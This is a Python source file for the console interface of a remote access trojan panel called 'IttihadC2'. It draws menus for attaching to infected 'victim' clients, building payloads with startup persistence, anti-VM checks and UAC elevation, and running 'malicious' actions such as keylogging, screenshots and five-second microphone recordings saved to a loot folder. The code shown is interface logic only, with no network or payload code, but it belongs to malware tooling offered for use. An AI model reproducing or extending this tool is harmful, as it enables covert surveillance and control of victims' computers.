import os, re, sys, shutil, ctypes, msvcrt, textwrap

try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

RST = "\x1b[0m"
BOLD = "\x1b[1m"
UNDER = "\x1b[4m"

def rgb(r, g, b):
    return f"\x1b[38;2;{r};{g};{b}m"

VERSION = "1.8"

WHITE = rgb(236, 228, 214)
SOFT = rgb(198, 186, 168)
GREY = rgb(140, 130, 116)
DIM = rgb(90, 84, 74)
BLUE = rgb(224, 146, 86)
GREEN = rgb(150, 178, 108)
YELLOW = rgb(238, 198, 122)
RED = rgb(214, 108, 92)
MAGENTA = rgb(206, 128, 106)
SELBG = "\x1b[48;2;46;40;36m"
SEL = rgb(226, 208, 180)

def clipboard_get():
    try:
        k32 = ctypes.windll.kernel32
        u32 = ctypes.windll.user32
        k32.GlobalLock.restype = ctypes.c_void_p
        k32.GlobalLock.argtypes = [ctypes.c_void_p]
        k32.GlobalUnlock.argtypes = [ctypes.c_void_p]
        u32.GetClipboardData.restype = ctypes.c_void_p
        u32.GetClipboardData.argtypes = [ctypes.c_uint]
        if not u32.OpenClipboard(None):
            return ""
        try:
            h = u32.GetClipboardData(13)
            if not h:
                return ""
            p = k32.GlobalLock(h)
            if not p:
                return ""
            try:
                return ctypes.wstring_at(p)
            finally:
                k32.GlobalUnlock(h)
        finally:
            u32.CloseClipboard()
    except Exception:
        return ""

def clipboard_set(text):
    try:
        k32 = ctypes.windll.kernel32
        u32 = ctypes.windll.user32
        k32.GlobalAlloc.restype = ctypes.c_void_p
        k32.GlobalLock.restype = ctypes.c_void_p
        k32.GlobalLock.argtypes = [ctypes.c_void_p]
        k32.GlobalUnlock.argtypes = [ctypes.c_void_p]
        buf = ctypes.create_unicode_buffer(str(text))
        size = ctypes.sizeof(buf)
        if not u32.OpenClipboard(None):
            return False
        try:
            u32.EmptyClipboard()
            h = k32.GlobalAlloc(0x0002, size)
            if not h:
                return False
            p = k32.GlobalLock(h)
            ctypes.memmove(p, buf, size)
            k32.GlobalUnlock(h)
            u32.SetClipboardData(13, h)
        finally:
            u32.CloseClipboard()
        return True
    except Exception:
        return False

def enable_vt():
    try:
        k32 = ctypes.windll.kernel32
        h = k32.GetStdHandle(-11)
        mode = ctypes.c_uint32()
        if k32.GetConsoleMode(h, ctypes.byref(mode)):
            k32.SetConsoleMode(h, mode.value | 0x0004)
        hi = k32.GetStdHandle(-10)
        if k32.GetConsoleMode(hi, ctypes.byref(mode)):
            k32.SetConsoleMode(hi, (mode.value | 0x0200) & ~0x0040)
    except Exception:
        pass

def set_title(text):
    try:
        ctypes.windll.kernel32.SetConsoleTitleW(text)
    except Exception:
        pass

def clear():
    os.system("cls" if os.name == "nt" else "clear")

IN_ALT = False

def mouse(on):
    try:
        seq = "\x1b[?1000h\x1b[?1006h" if on else "\x1b[?1000l\x1b[?1006l"
        sys.stdout.write(seq)
        sys.stdout.flush()
    except Exception:
        pass

def enter_screen():
    global IN_ALT
    IN_ALT = True
    try:
        sys.stdout.write("\x1b[?1049h\x1b[2J\x1b[3J\x1b[H")
        sys.stdout.flush()
        mouse(True)
    except Exception:
        pass

def leave_screen():
    global IN_ALT
    IN_ALT = False
    try:
        mouse(False)
        sys.stdout.write("\x1b[?25h\x1b[?1049l")
        sys.stdout.flush()
    except Exception:
        pass

HOTS = []
PENDING = []

def clear_clicks():
    PENDING.clear()

def click(row, c1, c2, value):
    PENDING.append((row, c1, c2, value))

def hit(x, y):
    for r, c1, c2, v in HOTS:
        if r == y - 1 and c1 <= x - 1 < c2:
            return v
    return None

def _rows(parts):
    return sum(p.count("\n") + 1 for p in parts)

def draw(frame):
    global HOTS
    HOTS = PENDING[:]
    PENDING.clear()
    sys.stdout.write("\x1b[2J\x1b[3J\x1b[H" + frame)
    sys.stdout.flush()

VIS = re.compile(r"\x1b\[[0-9;]*m")

def vis_len(s):
    return len(VIS.sub("", s))

def term_size(default=(100, 30)):
    try:
        sz = shutil.get_terminal_size(default)
        return sz.columns, sz.lines
    except Exception:
        return default

def center(text, width=None):
    width = width or term_size()[0]
    pad = max(0, (width - vis_len(text)) // 2)
    return " " * pad + text

def center_lines(text, width=None):
    return "\n".join(center(line, width) for line in str(text).split("\n"))

RAW_ANSI = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]")

def clean_line(line, width=None):
    s = RAW_ANSI.sub("", str(line)).replace("\t", "    ").replace("\r", "")
    s = "".join(ch if ch >= " " else " " for ch in s)
    if width and len(s) > width:
        s = s[:width]
    return s

def center_block(rows, width=None):
    width = width or term_size()[0]
    if not rows:
        return ""
    bw = max(vis_len(r) for r in rows)
    pad = " " * max(0, (width - bw) // 2)
    return "\n".join((pad + r).rstrip() for r in rows)

def panel(title, rows, width=None, color=BLUE, title_color=None):
    rows = [str(r) for r in rows] or [""]
    tplain = vis_len(title) if title else 0
    inner = max([vis_len(r) for r in rows] + [tplain + 3 if title else 0, 8])
    width = max(width or 0, inner + 4, tplain + 7 if title else 0)
    inner = width - 4
    tc = title_color or color
    if title:
        dash = "─" * max(1, width - tplain - 5)
        head = f"{color}┌─ {tc}{BOLD}{title}{RST}{color} {dash}┐{RST}"
    else:
        head = f"{color}┌{'─' * (width - 2)}┐{RST}"
    out = [head]
    for r in rows:
        out.append(f"{color}│{RST} {r}{' ' * max(0, inner - vis_len(r))} {color}│{RST}")
    out.append(f"{color}└{'─' * (width - 2)}┘{RST}")
    return "\n".join(out)

def grid_panel(title, names, selected, cols=3, min_inner=72, labels=None, click_base=None, row0=None):
    w, _ = term_size()
    cells = labels if labels is not None else [f"({i + 1}) {n}" for i, n in enumerate(names)]
    rows = [cells[i:i + cols] for i in range(0, len(cells), cols)]
    gap = "  "
    target = min(min_inner, max(30, w - 6))
    colw = max([len(c) for c in cells] + [1]) + 3
    colw = max(colw, (target - 4 - len(gap) * (cols - 1)) // cols)
    widths = [colw] * cols
    grid_w = sum(widths) + len(gap) * (cols - 1)
    inner = max(grid_w + 4, len(title) + 8, target)
    left = max(1, (inner - grid_w) // 2)
    right = max(0, inner - grid_w - left)
    out = [f"{BLUE}╔{'═' * inner}╗{RST}"]
    out.append(f"{BLUE}║{RST}{BOLD}{WHITE}{title.center(inner)}{RST}{BLUE}║{RST}")
    out.append(f"{BLUE}╠{'═' * inner}╣{RST}")
    for ri, row in enumerate(rows):
        parts = []
        for ci in range(cols):
            cell = row[ci] if ci < len(row) else ""
            if not cell:
                parts.append(" " * widths[ci])
                continue
            if ri * cols + ci == selected:
                pad = " " * max(0, widths[ci] - 2 - len(cell))
                parts.append(f"{SELBG}{BLUE}>{RST}{SELBG}{SEL} {cell}{pad}{RST}")
            else:
                text = ("  " + cell).ljust(widths[ci])
                parts.append(f"{SOFT}{text}{RST}")
        if click_base is not None and row0 is not None:
            pad = max(0, (w - (inner + 2)) // 2)
            col = pad + 1 + left
            for ci in range(len(row)):
                click(row0 + 3 + ri, col, col + widths[ci], click_base + ri * cols + ci)
                col += widths[ci] + len(gap)
        out.append(f"{BLUE}║{RST}{' ' * left}{gap.join(parts)}{' ' * right}{BLUE}║{RST}")
    out.append(f"{BLUE}╚{'═' * inner}╝{RST}")
    return "\n".join(out)

def crumbs(c, trail):
    bits = [f"{BOLD}{WHITE}{c.tag}{RST}"] + [f"{GREY}{t}{RST}" for t in trail]
    return f" {DIM}>{RST} ".join(bits)

def menu_rows(options, selected, start=1):
    tw = max(len(t) for t, _ in options)
    rows = []
    for i, (name, desc) in enumerate(options):
        num = f"({i + start})"
        if i == selected:
            rows.append(f"{BLUE}>{RST} {SEL}{num}{RST} {WHITE}{name.ljust(tw)}{RST}   {SOFT}{desc}{RST}")
        else:
            rows.append(f"  {BLUE}{num}{RST} {WHITE}{name.ljust(tw)}{RST}   {GREY}{desc}{RST}")
    return rows

ARROWS = {
    "H": "up", "P": "down", "K": "left", "M": "right",
    "I": "pgup", "Q": "pgdn", "G": "home", "O": "end", "S": "delete",
}

def _getch(timeout=None):
    if timeout is not None:
        import time
        end = time.time() + timeout
        while not msvcrt.kbhit():
            if time.time() >= end:
                return None
            time.sleep(0.01)
    return msvcrt.getwch()

def _csi(seq):
    if seq.startswith("<") and seq[-1] in "Mm":
        if seq[-1] == "m":
            return None
        try:
            b, x, y = [int(p) for p in seq[1:-1].split(";")]
        except Exception:
            return None
        if b & 0x40 or b & 0x20 or (b & 0x3) != 0:
            return None
        val = hit(x, y)
        return ("click", val) if val is not None else None
    table = {"A": "up", "B": "down", "C": "right", "D": "left", "H": "home", "F": "end"}
    if seq in table:
        return table[seq]
    if seq in ("1~", "7~"):
        return "home"
    if seq in ("4~", "8~"):
        return "end"
    if seq == "5~":
        return "pgup"
    if seq == "6~":
        return "pgdn"
    if seq == "3~":
        return "delete"
    return "other"

def read_raw(timeout=None):
    ch = _getch(timeout)
    if ch is None:
        return None
    if ch in ("\xe0", "\x00"):
        return ARROWS.get(msvcrt.getwch(), "other")
    if ch == "\x1b":
        nxt = _getch(0.03)
        if nxt is None:
            return "esc"
        if nxt == "[":
            seq = ""
            while len(seq) < 32:
                c = _getch(0.03)
                if c is None:
                    return "esc"
                seq += c
                if "@" <= c <= "~":
                    break
            return _csi(seq)
        if nxt == "O":
            c = _getch(0.03)
            return {"A": "up", "B": "down", "C": "right", "D": "left", "H": "home", "F": "end"}.get(c, "other")
        return "other"
    if ch == "\r":
        return "enter"
    if ch in ("\x08", "\x7f"):
        return "backspace"
    if ch == "\x03":
        raise KeyboardInterrupt
    return ch

def read_key(timeout=None):
    ch = read_raw(timeout)
    if ch is None or not isinstance(ch, str) or len(ch) != 1:
        return ch
    return ch.lower() if ch.isalpha() else ch
FONT = {
    "I": ["██╗", "██║", "██║", "██║", "██║", "╚═╝"],
    "T": ["████████╗", "╚══██╔══╝", "   ██║   ", "   ██║   ", "   ██║   ", "   ╚═╝   "],
    "H": ["██╗  ██╗", "██║  ██║", "███████║", "██╔══██║", "██║  ██║", "╚═╝  ╚═╝"],
    "A": [" █████╗ ", "██╔══██╗", "███████║", "██╔══██║", "██║  ██║", "╚═╝  ╚═╝"],
    "D": ["██████╗ ", "██╔══██╗", "██║  ██║", "██║  ██║", "██████╔╝", "╚═════╝ "],
    "R": ["██████╗ ", "██╔══██╗", "██████╔╝", "██╔══██╗", "██║  ██║", "╚═╝  ╚═╝"],
    "C": [" ██████╗ ", "██╔════╝ ", "██║      ", "██║      ", "╚██████╗ ", " ╚═════╝ "],
    "2": ["██████╗ ", "╚════██╗", " █████╔╝", "██╔═══╝ ", "███████╗", "╚══════╝"],
    " ": ["   ", "   ", "   ", "   ", "   ", "   "],
}

def _word_rows(word):
    rows = [""] * 6
    for ch in word:
        glyph = FONT.get(ch, FONT[" "])
        for i in range(6):
            rows[i] += glyph[i]
    return rows

def _grad_rows(rows, top, bottom):
    out = []
    for i, row in enumerate(rows):
        t = i / max(1, len(rows) - 1)
        r = int(top[0] + (bottom[0] - top[0]) * t)
        g = int(top[1] + (bottom[1] - top[1]) * t)
        b = int(top[2] + (bottom[2] - top[2]) * t)
        out.append(f"{BOLD}{rgb(r, g, b)}{row}{RST}")
    return out

def banner():
    rows = _word_rows("ITTIHADC2")
    maxw = max(len(r) for r in rows)
    rows = [r.ljust(maxw) for r in rows]
    return "\n".join(_grad_rows(rows, (248, 248, 248), (120, 126, 138)))

def boxed(parts, width=None):
    plain = "".join(p[0] for p in parts)
    inner = vis_len(plain)
    width = width or inner + 4
    pad = max(0, width - inner - 4)
    top = f"{BLUE}┌{'─' * (width - 2)}┐{RST}"
    body = "".join(p[1] for p in parts)
    bot = f"{BLUE}└{'─' * (width - 2)}┘{RST}"
    return f"{top}\n{BLUE}│{RST} {body}{' ' * pad} {BLUE}│{RST}\n{bot}"

def header_line():
    parts = [
        (" IttihadC2 ", f" {WHITE}{BOLD}IttihadC2{RST} "),
        (" | ", f" {DIM}|{RST} "),
        (" Made by PR ", f" {GREY}Made by {BLUE}PR{RST} "),
    ]
    return boxed(parts)

MAIN_NAMES = [
    "Sessions", "Build payload", "Listeners",
    "Add listener", "Help", "Open builds",
    "Credits", "Block IP", "Exit",
]
D_INDEX = len(MAIN_NAMES)

def main_frame(selected, count, addr, notice=None):
    width, _ = term_size()
    clear_clicks()
    out = ["", center_lines(banner(), width), "", center_lines(header_line(), width), ""]
    labels = [f"{i + 1}. {n}" for i, n in enumerate(MAIN_NAMES)]
    row0 = _rows(out)
    box = grid_panel("MAIN MENU", labels, selected if selected < D_INDEX else -1,
                     min_inner=64, labels=labels, click_base=0, row0=row0)
    out += [center(l, width) for l in box.split("\n")]
    out.append("")
    text = f" D - Clients [{count}] "
    pad = max(0, (width - len(text)) // 2)
    if selected == D_INDEX:
        dline = " " * pad + f"{SELBG}{SEL}{text}{RST}"
    else:
        dline = " " * pad + f"{BLUE}{text}{RST}"
    click(_rows(out), pad, pad + len(text), D_INDEX)
    out.append(dline)
    out.append(center(f"{DIM}listening · {addr}{RST}", width))
    if notice:
        out.append(center(notice, width))
    out.append("")
    out.append(center(f"{YELLOW}[Enter]{RST} open  {YELLOW}[D]{RST} clients  {YELLOW}[Q]{RST} quit", width))
    return "\n".join(out)

def clients_frame(clients, selected, notice=None):
    width, height = term_size()
    clear_clicks()
    window = max(4, min(12, height - 11))
    start = 0
    if selected >= window:
        start = selected - window + 1
    shown = clients[start:start + window]
    out = ["", center(f"{BOLD}{WHITE}CONNECTED CLIENTS{RST}  {DIM}[{len(clients)}]{RST}"), ""]
    head = f"  {'#':>2} {'ADDRESS':<22} {'USER@HOST':<30} {'ROLE':<6} {'CMDS':>4}"
    rows = [f"{BLUE}{head}{RST}", f"{DIM}{'─' * len(head)}{RST}"]
    if not clients:
        rows.append(f"{DIM}No clients connected. Waiting for a session...{RST}")
    for i, c in enumerate(shown):
        idx = start + i
        num = f"{idx + 1:>2}"
        addr = f"{c.id:<22}"
        tag = f"{c.tag[:30]:<30}"
        role_txt = "admin " if c.elevated else "user  "
        role_col = GREEN if c.elevated else YELLOW
        cmds = f"{len(c.cmds):>4}"
        if idx == selected:
            line = f"{SELBG}{BLUE}>{RST}{SELBG}{SEL} {num} {addr} {tag} {role_col}{role_txt}{SELBG} {cmds}{RST}"
        else:
            line = f"  {GREY}{num}{RST} {SOFT}{addr} {tag}{RST} {role_col}{role_txt}{RST} {GREY}{cmds}{RST}"
        rows.append(line)
    inner = max(vis_len(r) for r in rows)
    box = []
    box.append(f"{BLUE}┌{'─' * (inner + 2)}┐{RST}")
    for r in rows:
        box.append(f"{BLUE}│{RST} {r}{' ' * max(0, inner - vis_len(r))} {BLUE}│{RST}")
    box.append(f"{BLUE}└{'─' * (inner + 2)}┘{RST}")
    base = _rows(out)
    pad = max(0, (width - (inner + 2)) // 2)
    for i in range(len(shown)):
        click(base + 3 + i, pad, pad + inner + 2, start + i)
    out += [center(l) for l in box]
    if len(clients) > window:
        out.append("")
        out.append(center(f"{DIM}{start + 1}-{start + len(shown)} of {len(clients)}{RST}"))
    if notice:
        out.append("")
        out.append(center(notice))
    out.append("")
    out.append(center(f"{YELLOW}[Arrows]{RST} {SOFT}Select{RST}   {YELLOW}[Enter/Click]{RST} {SOFT}Attach{RST}   {YELLOW}[Esc]{RST} {SOFT}Back{RST}"))
    return "\n".join(out)

def block_intro_frame():
    width, _ = term_size()
    out = [
        "", center_lines(header_line(), width), "",
        center(f"{BOLD}{WHITE}Block IP{RST}", width), "",
        center(f"{SOFT}Enter an IP address to block it from the RAT forever.{RST}", width),
        center(f"{DIM}Saved in blocked.db · block / unblock later from the Block IP menu{RST}", width),
        "",
        center(f"{YELLOW}[Esc]{RST} {SOFT}Back{RST}", width),
        "",
    ]
    return "\n".join(out)

def block_menu_frame(options, selected, notice=None):
    width, _ = term_size()
    clear_clicks()
    rows = menu_rows(options, selected)
    box = panel("BLOCK IP", rows, width=max(52, min(width - 6, 84)), title_color=WHITE)
    out = ["", center_lines(header_line(), width), "",
           center(f"{BOLD}{WHITE}Block IP{RST}", width), ""]
    out += [center(l) for l in box.split("\n")]
    if notice:
        out += ["", center(notice, width)]
    out += ["", center(f"{YELLOW}[Arrows]{RST} {SOFT}Select{RST}   {YELLOW}[Enter]{RST} {SOFT}Open{RST}   "
                       f"{YELLOW}[1-2]{RST} {SOFT}Pick{RST}   {YELLOW}[Esc]{RST} {SOFT}Back{RST}", width)]
    return "\n".join(out)

def blocked_frame(ips, selected, notice=None):
    width, _ = term_size()
    clear_clicks()
    rows = []
    if not ips:
        rows.append(f"{DIM}No blocked IPs in blocked.db.{RST}")
    for i, ip in enumerate(ips):
        if i == selected:
            rows.append(f"{BLUE}>{RST} {SEL}{i + 1}. {ip}{RST}")
        else:
            rows.append(f"  {SOFT}{i + 1}. {ip}{RST}")
    box = panel("UNBLOCK IP", rows, width=max(52, min(width - 6, 84)), title_color=WHITE)
    out = ["", center_lines(header_line(), width), "",
           center(f"{BOLD}{WHITE}Unblock IP{RST}  {DIM}[{len(ips)}]{RST}", width), ""]
    out += [center(l) for l in box.split("\n")]
    if ips:
        out += ["", center(f"{SOFT}Pick an IP from blocked.db to remove it.{RST}", width)]
    if notice:
        out += ["", center(notice, width)]
    if ips:
        out += ["", center(f"{YELLOW}[Arrows]{RST} {SOFT}Select{RST}   {YELLOW}[Enter]{RST} {SOFT}Unblock{RST}   "
                           f"{YELLOW}[1-9]{RST} {SOFT}Pick{RST}   {YELLOW}[Esc]{RST} {SOFT}Back{RST}", width)]
    else:
        out += ["", center(f"{YELLOW}[Esc]{RST} {SOFT}Back{RST}", width)]
    return "\n".join(out)

def help_frame():
    width, _ = term_size()
    lines = [
        "1-9 pick  ·  arrows move  ·  Enter open  ·  D clients  ·  Q quit  ·  Esc back",
        "Clients: Up/Down select  ·  Enter/Click attach  ·  Esc back",
        "Panel: pick category  ·  Enter/Click run  ·  Esc back",
        "Input: Left/Right/Home/End edit  ·  Enter run  ·  Esc back",
        "Result: Up/Down/PgUp/PgDn scroll  ·  Enter/Esc back",
        "System: sysinfo  ·  env  ·  isadmin  ·  elevate  ·  screenshot  ·  keylogger",
        "Build: (1) manual host:port  ·  (2) pastebin raw URL with host:port",
        "Build options: Add-Startup  ·  Anti-VM  ·  UAC manifest",
        "Client Settings: Restart  ·  Update  ·  Uninstall  ·  Close",
        "Block IP: (1) Block an IP  ·  (2) Unblock from blocked.db  ·  Esc back",
    ]
    out = ["", center_lines(header_line(), width), "", center(f"{WHITE}{BOLD}Help{RST}", width), ""]
    out += [center(f"{SOFT}{l}{RST}", width) if l else "" for l in lines]
    out += ["", center(f"{YELLOW}Press any key{RST}", width)]
    return "\n".join(out)

def credits_frame():
    width, _ = term_size()
    lines = [
        f"{WHITE}{BOLD}IttihadC2{RST}",
        "",
        f"{SOFT}Made by {BOLD}{BLUE}PR{RST}",
        "",
        f"{BLUE}https://github.com/zlmokah{RST}",
        f"{BLUE}https://t.me/hostcost{RST}",
        f"{BLUE}https://www.youtube.com/@zlmokah{RST}",
    ]
    out = ["", center_lines(header_line(), width), ""]
    out += [center(l, width) if l else "" for l in lines]
    out += ["", center(f"{YELLOW}Press any key to go back{RST}", width)]
    return "\n".join(out)

def session_frame(c, options, selected, notice=None):
    clear_clicks()
    role = f"{GREEN}administrator{RST}" if c.elevated else f"{YELLOW}standard user{RST}"
    info = f"{GREY}id{RST} {SOFT}{c.id}{RST}   {GREY}role{RST} {role}   {GREY}commands{RST} {SOFT}{len(c.cmds) or 40}{RST}"
    out = ["", center(crumbs(c, ["control panel"])), "", center(info), ""]
    row0 = _rows(out)
    box = grid_panel("CONTROL PANEL", [name for name, _ in options], selected,
                     click_base=0, row0=row0)
    out += [center(l) for l in box.split("\n")]
    out += ["", center(f"{BLUE}>{RST} {SOFT}{options[selected][1]}{RST}")]
    if notice:
        out += ["", center(notice)]
    out += ["", center(f"{YELLOW}[Arrows]{RST} {SOFT}Move{RST}   {YELLOW}[Enter/Click]{RST} {SOFT}Open{RST}   {YELLOW}[1-9]{RST} {SOFT}Quick pick{RST}   {YELLOW}[Esc]{RST} {SOFT}Back{RST}")]
    return "\n".join(out)

def category_frame(c, cat, items, selected, notice=None):
    clear_clicks()
    out = ["", center(crumbs(c, ["control panel", cat])), ""]
    row0 = _rows(out)
    box = grid_panel(cat.upper(), [name for name, _ in items], selected,
                     click_base=0, row0=row0)
    out += [center(l) for l in box.split("\n")]
    out += ["", center(f"{BLUE}>{RST} {SOFT}{items[selected][1]}{RST}")]
    if notice:
        out += ["", center(notice)]
    out += ["", center(f"{YELLOW}[Arrows]{RST} {SOFT}Move{RST}   {YELLOW}[Enter/Click]{RST} {SOFT}Run{RST}   {YELLOW}[1-9]{RST} {SOFT}Quick pick{RST}   {YELLOW}[Esc]{RST} {SOFT}Back{RST}")]
    return "\n".join(out)

def input_frame(c, trail, desc, fields, values, active, buf, error=None, pos=None):
    w, _ = term_size()
    limit = max(16, w - 24)
    label, hint = fields[active]
    pos = len(buf) if pos is None else max(0, min(pos, len(buf)))
    start = max(0, pos - limit) if pos > limit else 0
    if len(buf) - start < limit:
        start = max(0, len(buf) - limit)
    shown = buf[start:start + limit]
    typed = f"{WHITE}{shown}{RST}"
    out = ["", center(crumbs(c, trail)), "", center(f"{SOFT}{desc}{RST}"), ""]
    for i in range(active):
        out.append(center(f"{GREY}{fields[i][0]}{RST}  {GREEN}{values[i]}{RST}"))
    if active:
        out.append("")
    out.append(center(f"{BOLD}{GREEN}${RST} {SEL}{label}{RST}{SOFT}:{RST} {typed}"))
    if hint:
        out.append(center(f"{DIM}{hint}{RST}"))
    if error:
        out += ["", center(err(error))]
    out += ["", center(f"{YELLOW}[Enter]{RST} {SOFT}Run{RST}   {YELLOW}[<-/->]{RST} {SOFT}Move{RST}   {YELLOW}[Esc]{RST} {SOFT}Back{RST}   {YELLOW}[Backspace]{RST} {SOFT}Delete{RST}")]
    return "\n".join(out)

def mic_pick_frame(c, devs, selected):
    width, _ = term_size()
    clear_clicks()
    rows = []
    for i, (idx, name) in enumerate(devs):
        if i == selected:
            rows.append(f"{BLUE}>{RST} {SEL}{i + 1}. [{idx}] {name}{RST}")
        else:
            rows.append(f"  {SOFT}{i + 1}. [{idx}] {name}{RST}")
    box = panel("MICROPHONES", rows, width=max(48, min(width - 6, 84)), title_color=WHITE)
    out = ["", center(crumbs(c, ["control panel", "malicious", "mic"])), "", center(f"{SOFT}Pick a microphone to record 5 seconds{RST}"), ""]
    out += [center(l) for l in box.split("\n")]
    out += ["", center(f"{YELLOW}[Arrows]{RST} {SOFT}Move{RST}   {YELLOW}[Enter]{RST} {SOFT}Record 5s{RST}   {YELLOW}[Esc]{RST} {SOFT}Back{RST}")]
    return "\n".join(out)

def mic_rec_frame(c, name, elapsed, total=5.0):
    width, _ = term_size()
    total = float(total or 5.0)
    elapsed = max(0.0, min(float(elapsed or 0.0), total))
    bar_w = 28
    filled = int(round(bar_w * elapsed / total))
    bar = "█" * filled + "░" * (bar_w - filled)
    rows = [
        f"{BOLD}{GREEN}${RST} {SOFT}{name}{RST}",
        "",
        f"{WHITE}Recording {total:.0f} seconds{RST}   {GREY}{elapsed:.1f} / {total:.1f}s{RST}",
        f"{BLUE}{bar}{RST}",
    ]
    box = panel("RECORDING MICROPHONE", rows, width=max(52, min(width - 6, 86)), title_color=WHITE)
    out = ["", center(crumbs(c, ["control panel", "malicious", "mic"])), ""]
    out += [center(l) for l in box.split("\n")]
    out += ["", center(f"{DIM}saving to loot/Mic/{c.tag} when done...{RST}")]
    return "\n".join(out)

def chat_frame(c, trail, messages, buf, pos=None):
    w, h = term_size()
    box_w = max(52, min(w - 6, 96))
    inner = box_w - 4
    max_lines = max(6, h - 15)
    rows = []
    for who, text in messages:
        text = str(text)
        if who == "you":
            tag, tag_len, indent, color = f"{GREEN}you{RST}    {GREY}>{RST} ", 9, " " * 9, SEL
        elif who == "victim":
            tag, tag_len, indent, color = f"{RED}victim{RST} {GREY}>{RST} ", 9, " " * 9, WHITE
        else:
            tag, tag_len, indent, color = f"{DIM}[*]{RST} ", 4, " " * 4, GREY
        width = max(12, inner - tag_len)
        parts = textwrap.wrap(text, width) or [""]
        for i, part in enumerate(parts):
            rows.append(f"{tag}{color}{part}{RST}" if i == 0 else f"{indent}{color}{part}{RST}")
    if not rows:
        rows = [f"{DIM}no messages yet{RST}"]
    rows = rows[-max_lines:]
    box = panel("CHAT", rows, width=box_w, title_color=WHITE)
    limit = max(16, w - 24)
    pos = len(buf) if pos is None else max(0, min(pos, len(buf)))
    start = max(0, pos - limit) if pos > limit else 0
    if len(buf) - start < limit:
        start = max(0, len(buf) - limit)
    shown = buf[start:start + limit]
    out = ["", center(crumbs(c, trail)), ""]
    out += [center(l) for l in box.split("\n")]
    out += ["", center(f"{BOLD}{GREEN}${RST} {SEL}{shown}{RST}"), ""]
    out += [center(f"{YELLOW}[Enter]{RST} {SOFT}Send{RST}   {YELLOW}[Esc]{RST} {SOFT}End chat{RST}   {YELLOW}[Backspace]{RST} {SOFT}Delete{RST}")]
    return "\n".join(out)

def status_frame(c, trail, text):
    return "\n".join(["", center(crumbs(c, trail)), "", center(f"{BOLD}{GREEN}${RST} {SOFT}{text}{RST}")])

def result_frame(c, trail, status, lines, offset=0):
    w, h = term_size()
    box_w = max(40, min(w - 6, 112))
    inner = box_w - 4
    clean = [clean_line(l, inner) for l in lines]
    if not clean:
        clean = [f"{DIM}[~] no output{RST}"]
    max_body = max(4, h - 12)
    body_h = min(len(clean), max_body)
    offset = max(0, min(offset, max(0, len(clean) - body_h)))
    view = clean[offset:offset + body_h]
    rows = view + [""] * (body_h - len(view))
    box = panel(clean_line(trail[-1]), rows, width=box_w, title_color=WHITE)
    out = ["", center(crumbs(c, trail)), "", center(status), ""]
    out += [center(l) for l in box.split("\n")]
    if len(clean) > body_h:
        out += ["", center(f"{DIM}lines {offset + 1}-{offset + len(view)} of {len(clean)}{RST}")]
    out += ["", center(f"{YELLOW}[Up/Down]{RST} {SOFT}Scroll{RST}   {YELLOW}[PgUp/PgDn]{RST} {SOFT}Page{RST}   {YELLOW}[Enter/Esc]{RST} {SOFT}Back{RST}")]
    return "\n".join(out), body_h

def prompt(text="ittihad:~$ "):
    return f"{BOLD}{GREEN}{text}{RST}"

def ok(msg):
    return f"{GREEN}[+]{RST} {msg}"

def err(msg):
    return f"{RED}[!]{RST} {msg}"

def info(msg):
    return f"{BLUE}[*]{RST} {msg}"

class AskCancelled(Exception):
    pass

def pause(text="press any key to return"):
    sys.stdout.write(f"\n{DIM}{text}{RST}")
    sys.stdout.flush()
    try:
        while read_raw(0.1) is None:
            pass
    finally:
        sys.stdout.write("\n")
        sys.stdout.flush()

def ask(label, default=None):
    suffix = f" [{default}]" if default is not None else ""
    if IN_ALT:
        mouse(False)
    try:
        sys.stdout.write(f"{YELLOW}?{RST} {SOFT}{label}{suffix}: {RST}")
        sys.stdout.flush()
        buf = []
        while True:
            try:
                key = read_raw(None)
            except KeyboardInterrupt:
                sys.stdout.write("\n")
                sys.stdout.flush()
                raise AskCancelled()
            if key is None:
                continue
            if key == "enter":
                break
            if key == "esc":
                sys.stdout.write("\n")
                sys.stdout.flush()
                raise AskCancelled()
            if key == "backspace":
                if buf:
                    buf.pop()
                    sys.stdout.write("\b \b")
                    sys.stdout.flush()
                continue
            if key == "\x16":
                pasted = clipboard_get().replace("\r\n", " ").replace("\n", " ").replace("\r", " ")
                pasted = "".join(ch if ch >= " " else " " for ch in pasted)
                if pasted:
                    buf.extend(pasted)
                    sys.stdout.write(pasted)
                    sys.stdout.flush()
                continue
            if isinstance(key, str) and len(key) == 1 and key >= " " and key != "\x7f":
                buf.append(key)
                sys.stdout.write(key)
                sys.stdout.flush()
        sys.stdout.write("\n")
        sys.stdout.flush()
        val = "".join(buf).strip()
        return val or default
    finally:
        if IN_ALT:
            mouse(True)

